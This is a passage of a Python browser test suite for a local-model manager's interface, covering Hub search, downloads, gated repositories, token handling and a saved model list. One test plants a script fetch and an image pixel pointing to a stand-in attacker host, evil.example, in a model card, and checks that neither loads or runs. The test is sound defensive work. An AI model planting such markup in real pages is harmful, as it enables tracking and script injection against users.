            results[f"{t}: exactly one file is recommended for this machine"] = await page.js("document.querySelectorAll('.lm-table tr[data-recommended=\"1\"]').length === 1 && document.querySelector('.lm-table tr[data-recommended=\"1\"]').dataset.file === 'Coder-Q4_K_M.gguf'")
            results[f"{t}: a gated repository without a token cannot be downloaded, and says why"] = await page.js("(() => { const b = document.querySelector('.lm-table tr[data-file=\"Coder-Q4_K_M.gguf\"] button'); return b.disabled && b.title.includes('save a token first'); })()")
            results[f"{t}: a split set says why it cannot be downloaded"] = await page.js("document.querySelector('.lm-table tr[data-file=\"Coder-Q8_0-00001-of-00002.gguf\"] button').title.includes('Split into 2 parts')")
            results[f"{t}: the card is plain text: no script, image or link element inside it, and the markup is shown as written"] = await page.js("(() => { const c = document.querySelector('.lm-card'); return c.children.length === 0 && c.textContent.includes('<script>fetch(') && c.textContent.includes('![pixel](https://evil.example/p.png)') && c.querySelectorAll('script, img, a, iframe').length === 0; })()")
            results[f"{t}: nothing of the card was loaded or run"] = await page.js("![...performance.getEntriesByType('resource')].some(r => r.name.includes('evil.example')) && !window.__pwned")
            results[f"{t}: a link of the card is listed only as https, opens on a press, and an image address is a link, not an image"] = await page.js("(() => { const a = [...document.querySelectorAll('.lm-links a')]; return a.length === 2 && a.every(x => x.href.startsWith('https://') && x.target === '_blank' && x.rel.includes('noopener') && x.rel.includes('noreferrer')) && a[0].href === 'https://evil.example/p.png' && a[1].href === 'https://example.org/paper' && !document.querySelector('.lm-links').innerHTML.includes('javascript:'); })()")
            await page.shot(f"dialog-{theme}-1200x820")
        await page.js("document.documentElement.dataset.theme = 'dark'")
        # With a token saved the gated repository can be downloaded
        local(hub=dict(hubdata, token=True, repos={"acme/Coder-GGUF": dict(repo, tokenSet=True)}))
        await page.js("[...document.querySelectorAll('.ui-dialog-head button')].find(b => b.textContent === 'Close').click()")
        await page.until("!document.querySelector('.ui-dialog')", "the dialog closes")
        await press(page, "document.querySelector('.lm-hit')", "Open")
        await page.until("!!document.querySelector('.lm-dialog')", "the dialog again")
        await press(page, "document.querySelector('.lm-table tr[data-file=\"Coder-Q4_K_M.gguf\"]')", "Download")
        await got('POST /api/local-models/downloads {"repo": "acme/Coder-GGUF", "file": "Coder-Q4_K_M.gguf"}')
        await page.until("!document.querySelector('.ui-dialog')", "the dialog closes after Download")
        results["dialog: Download posts the repository and the chosen file, and closes the dialog"] = True
        # The token field: saved, never shown
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Hugging Face token\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'hf_SECRETTOKEN0123'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        results["token: the field is a password field"] = await page.js("document.querySelector('input[aria-label=\"Hugging Face token\"]').type === 'password'")
        await press(page, "document.body", "Save token")
        await got("PUT /api/local-models/hub/token")
        await page.until("document.querySelector('input[aria-label=\"Hugging Face token\"]').value === ''", "the field is emptied")
        results["token: after saving the token is not in the page"] = await page.js("!document.body.innerHTML.includes('SECRETTOKEN') && document.body.textContent.includes('A token is saved')")

        # ---- my list: empty with the suggestions button, the refusals note once, a note, remove, Add to my list
        mk = lambda repo, files, **kw: dict({"repo": repo, "note": "", "license": "apache-2.0", "licenseWarnings": [], "added": "2026-11-29", "sparse": False, "files": files}, **kw)
        pf = lambda f, mb, cls, label="", **kw: dict({"file": f, "sizeMb": mb, "label": label, "placement": pl(cls, "Split across 2 cards by layers; the slowest card sets the speed" if cls == "allCards" else None), "downloaded": False, "measured": None}, **kw)
        seed = [mk("acme/Small-GGUF", [pf("small-Q8_0.gguf", 8300, "oneCard", "12 GB")]), mk("acme/Big-GGUF", [pf("big-Q2_K.gguf", 10000, "oneCard", "12 GB"), pf("big-Q5_K_M.gguf", 18000, "allCards", "24 GB")], license="llama3.1")]
        for theme in ("dark", "light"):
            await show(theme, "mine-empty", dict(build(), library=lib, picks=[], seed=seed))
            t = f"{theme}/my list"
            results[f"{t}: an empty list offers the verified suggestions and shows the refusals note once"] = await page.js("(() => { const n = document.querySelector('[data-note=refusals]'); return document.querySelectorAll('[data-note=refusals]').length === 1 && n.textContent.includes(\"KAgent's own permission rules, approvals and spoken confirmation do not depend on the model and stay as they are; what such a model will write is the owner's responsibility.\") && [...document.querySelectorAll('button')].some(b => b.textContent === 'Add the verified suggestions'); })()")
            await page.shot(f"mine-empty-{theme}-1200x820")
        await press(page, "document.body", "Add the verified suggestions")
        await got("POST /api/local-models/picks/seed")
        await page.until("document.querySelectorAll('.lm-pick').length === 2", "two rows after the suggestions")
        results["my list: each row shows size and fit, and the speed is not measured yet"] = await page.js("(() => { const r = document.querySelector('.lm-pick[data-repo=\"acme/Big-GGUF\"]'); const t = r.textContent; return t.includes('9.8 GB') && t.includes('17.6 GB') && t.includes('Fits one card') && t.includes('Fits all cards') && t.includes('12 GB:') && t.includes('24 GB:') && t.includes('speed: not measured yet'); })()")
        results["my list: no speed or score claim is shown"] = await page.js("!document.querySelector('.lm-pick').textContent.includes('tokens/s') && !document.querySelector('.lm-pick').textContent.includes('score')")
        await press(page, "document.querySelector('[data-note=refusals]')", "Got it")
        await page.until("!document.querySelector('[data-note=refusals]')", "the note is dismissed")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Note on acme/Big-GGUF\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'for the coding agent'); i.focus(); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        await asyncio.sleep(0.3)
        await page.js("document.querySelector('input[aria-label=\"Note on acme/Big-GGUF\"]').dispatchEvent(new FocusEvent('focusout', {bubbles: true}))")
        await got('PUT /api/local-models/picks {"repo": "acme/Big-GGUF", "note": "for the coding agent"}')
        await press(page, "document.querySelector('.lm-pick[data-repo=\"acme/Small-GGUF\"]')", "Remove")
        await got('DELETE /api/local-models/picks {"repo": "acme/Small-GGUF"}')
        await page.until("document.querySelectorAll('.lm-pick').length === 1", "one row after Remove")
        results["my list: a note is saved on leaving the field, and Remove takes the model off"] = True
        results["my list: dismissing the note is kept in the browser, for next time"] = await page.js("localStorage.getItem('kagent.lm.refusalNote') === '1'")
        await show("dark", "mine-add", dict(build(), library=lib, picks=[], hub=hubdata))
        results["my list: the note is back on a visit with nothing stored (it is shown once per browser)"] = await page.js("!!document.querySelector('[data-note=refusals]')")
        await page.js("(() => { const i = document.querySelector('input[aria-label=\"Search the Hub\"]'); const set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set; set.call(i, 'qwen'); i.dispatchEvent(new Event('input', {bubbles: true})); })()")
        await press(page, "document.body", "Search")
        await page.until("document.querySelectorAll('.lm-hit').length === 5", "hits")
        await press(page, "document.querySelector('.lm-hit')", "Add to my list")
        await got('POST /api/local-models/picks {"repo": "unsloth/Qwen3-Coder-30B-A3B-Instruct-GGUF"}')
        await page.until("[...document.querySelector('.lm-hit').querySelectorAll('button')].some(b => b.textContent === 'In my list' && b.disabled)", "the hit says it is in the list")
        results["find: Add to my list posts the repository and the hit then says In my list"] = True

        # ---- narrow
        for theme in ("dark", "light"):
            await show(theme, "narrow", dict(build(installed=["qwen2.5:7b-instruct"], pulls=[{"id": "gemma3:4b", "state": "pulling", "doneMb": 900, "totalMb": 3300}]), library=lib), w=700, h=500)
            results[f"{theme}/700x500: no horizontal scroll"] = await page.js("document.documentElement.scrollWidth <= window.innerWidth + 1 && document.querySelector('.ui-section-scroll').scrollWidth <= document.querySelector('.ui-section-scroll').clientWidth + 1")
            results[f"{theme}/700x500: the library card stays inside the page"] = await page.js("[...document.querySelectorAll('.lm-file, .lm-dir')].every(r => r.getBoundingClientRect().right <= window.innerWidth + 1)")
            results[f"{theme}/700x500: rows stay inside the page"] = await page.js("[...document.querySelectorAll('.lm-row')].every(r => r.getBoundingClientRect().right <= window.innerWidth + 1)")

        results["no console errors"] = not page.errors
        if page.errors:
            print("ERRORS", page.errors[:5])
    return report(results)


sys.exit(asyncio.run(main()))
